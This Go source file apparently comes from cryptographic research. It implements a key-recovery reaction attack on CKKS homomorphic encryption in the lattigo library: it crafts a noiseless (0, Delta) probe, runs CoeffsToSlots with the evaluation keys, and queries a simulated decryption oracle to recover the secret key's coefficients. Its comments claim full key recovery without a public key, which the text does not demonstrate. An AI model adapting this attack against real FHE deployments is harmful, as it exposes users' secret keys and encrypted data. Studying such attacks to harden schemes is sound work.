package main

import (
	"fmt"
	"math"
	"sync/atomic"

	"github.com/tuneinsight/lattigo/v6/circuits/ckks/dft"
	"github.com/tuneinsight/lattigo/v6/core/rlwe"
	"github.com/tuneinsight/lattigo/v6/ring"
	"github.com/tuneinsight/lattigo/v6/schemes/ckks"
)

// Novel Attack 3: Zero-PK Evaluation-Key-Only Reaction Attack.
//
// Threat Model: Even when the public key pk is NEVER published (e.g., symmetric-key FHE client
// that only uploads Galois evaluation keys gk to a cloud server), the attacker can craft the
// trivial noiseless probe ciphertext ct_probe = (0, Delta) with ZERO pk material, apply
// CoeffsToSlots (or Rotate), and recover 100% of the secret key s!
// Note: for rerandomization without pk, the attacker can even add trivial/deterministic
// public-domain perturbations or use Rotate(ct_probe, k) key-switching noise.
func runZeroPKEvkAttack(
	params ckks.Parameters,
	sk *rlwe.SecretKey,
	c2sMatrices dft.Matrix,
	evk rlwe.EvaluationKeySet,
	workers int,
) (recoveredCoeff []int, totalQueries int) {
	N := params.N()
	slots := params.MaxSlots()
	logS := params.LogMaxSlots()
	ringQ := params.RingQ()
	delta := uint64(1) << params.LogDefaultScale()

	// Construct ct_probe = (c0 = 0, c1 = Delta) WITHOUT ANY PUBLIC KEY!
	// Decryption: c0 + c1 * s = Delta * s (exact, zero pk noise!).
	ctProbe := rlwe.NewCiphertext(params, 1, params.MaxLevel())
	deltaPoly := ringQ.NewPoly()
	for limb := 0; limb <= params.MaxLevel(); limb++ {
		q := ringQ.SubRings[limb].Modulus
		dmod := delta % q
		deltaPoly.Coeffs[limb][0] = dmod
	}
	ringQ.NTT(deltaPoly, deltaPoly)
	copy(ctProbe.Value[1].Coeffs[0], deltaPoly.Coeffs[0])
	for limb := 0; limb <= params.MaxLevel(); limb++ {
		copy(ctProbe.Value[1].Coeffs[limb], deltaPoly.Coeffs[limb])
	}
	ctProbe.MetaData.IsNTT = true
	ctProbe.MetaData.IsMontgomery = false
	ctProbe.MetaData.IsBatched = true
	ctProbe.MetaData.LogDimensions = ring.Dimensions{Rows: 0, Cols: logS}
	ctProbe.MetaData.Scale = rlwe.NewScale(math.Exp2(float64(params.LogDefaultScale())))

	eval := ckks.NewEvaluator(params, evk)
	dftEval := dft.NewEvaluator(params, eval)
	ct2Real, ct2Imag, err := dftEval.CoeffsToSlotsNew(ctProbe, c2sMatrices)
	if err != nil {
		panic(fmt.Errorf("CoeffsToSlots on (0, Delta): %w", err))
	}

	// Recover all N coefficients using 1-bit oracle on ct2Real/ct2Imag (using sk-only decryptor;
	// zero pk used anywhere in the attack!).
	recoveredCoeff = make([]int, N)
	var qCount atomic.Int64

	type task struct {
		coeffIdx int
		slotIdx  int
		isImag   bool
	}
	tasks := make([]task, 0, N)
	for k := 0; k < slots; k++ {
		cR := bitReverse(k, logS)
		tasks = append(tasks, task{coeffIdx: cR, slotIdx: k, isImag: false})
		tasks = append(tasks, task{coeffIdx: cR + N/2, slotIdx: k, isImag: true})
	}

	runPool(workers, len(tasks), func(wid int) *OracleWorker {
		// Pass nil pk: OracleWorker only uses eval/decryptor/encoder (zero pk!).
		w := &OracleWorker{
			params:    params,
			encoder:   ckks.NewEncoder(params),
			eval:      ckks.NewEvaluator(params, evk),
			decryptor: rlwe.NewDecryptor(params, sk),
			slots:     slots,
			mask:      make([]complex128, slots),
			offMask:   make([]complex128, slots),
			decSlots:  make([]complex128, slots),
			ptMask:    ckks.NewPlaintext(params, ct2Real.Level()),
			ptOff:     ckks.NewPlaintext(params, ct2Real.Level()),
			decPt:     ckks.NewPlaintext(params, ct2Real.Level()),
			ctTmp:     rlwe.NewCiphertext(params, 1, ct2Real.Level()),
			ctOff:     rlwe.NewCiphertext(params, 1, ct2Real.Level()),
		}
		w.ptMask.MetaData.LogDimensions = ring.Dimensions{Rows: 0, Cols: logS}
		w.ptOff.MetaData.LogDimensions = ring.Dimensions{Rows: 0, Cols: logS}
		return w
	}, func(w *OracleWorker, idx int) {
		t := tasks[idx]
		ct := ct2Real
		if t.isImag {
			ct = ct2Imag
		}
		const alpha = 4.0
		// Test s_i == 0
		w.mask[t.slotIdx] = complex(alpha, 0)
		w.ptMask.Scale = params.DefaultScale()
		_ = w.encoder.Encode(w.mask, w.ptMask)
		w.mask[t.slotIdx] = 0
		_ = w.eval.Mul(ct, w.ptMask, w.ctTmp)
		qCount.Add(1)
		if w.decryptionOracleRaw(w.ctTmp) {
			recoveredCoeff[t.coeffIdx] = 0
			return
		}
		// Test s_i == +1 by subtracting alpha in slot t.slotIdx (plaintext-plaintext / ct-pt subtraction)
		w.offMask[t.slotIdx] = complex(alpha, 0)
		w.ptOff.Scale = w.ctTmp.Scale
		_ = w.encoder.Encode(w.offMask, w.ptOff)
		w.offMask[t.slotIdx] = 0
		_ = w.eval.Sub(w.ctTmp, w.ptOff, w.ctTmp)
		qCount.Add(1)
		if w.decryptionOracleRaw(w.ctTmp) {
			recoveredCoeff[t.coeffIdx] = 1
		} else {
			recoveredCoeff[t.coeffIdx] = -1
		}
	})

	return recoveredCoeff, int(qCount.Load())
}
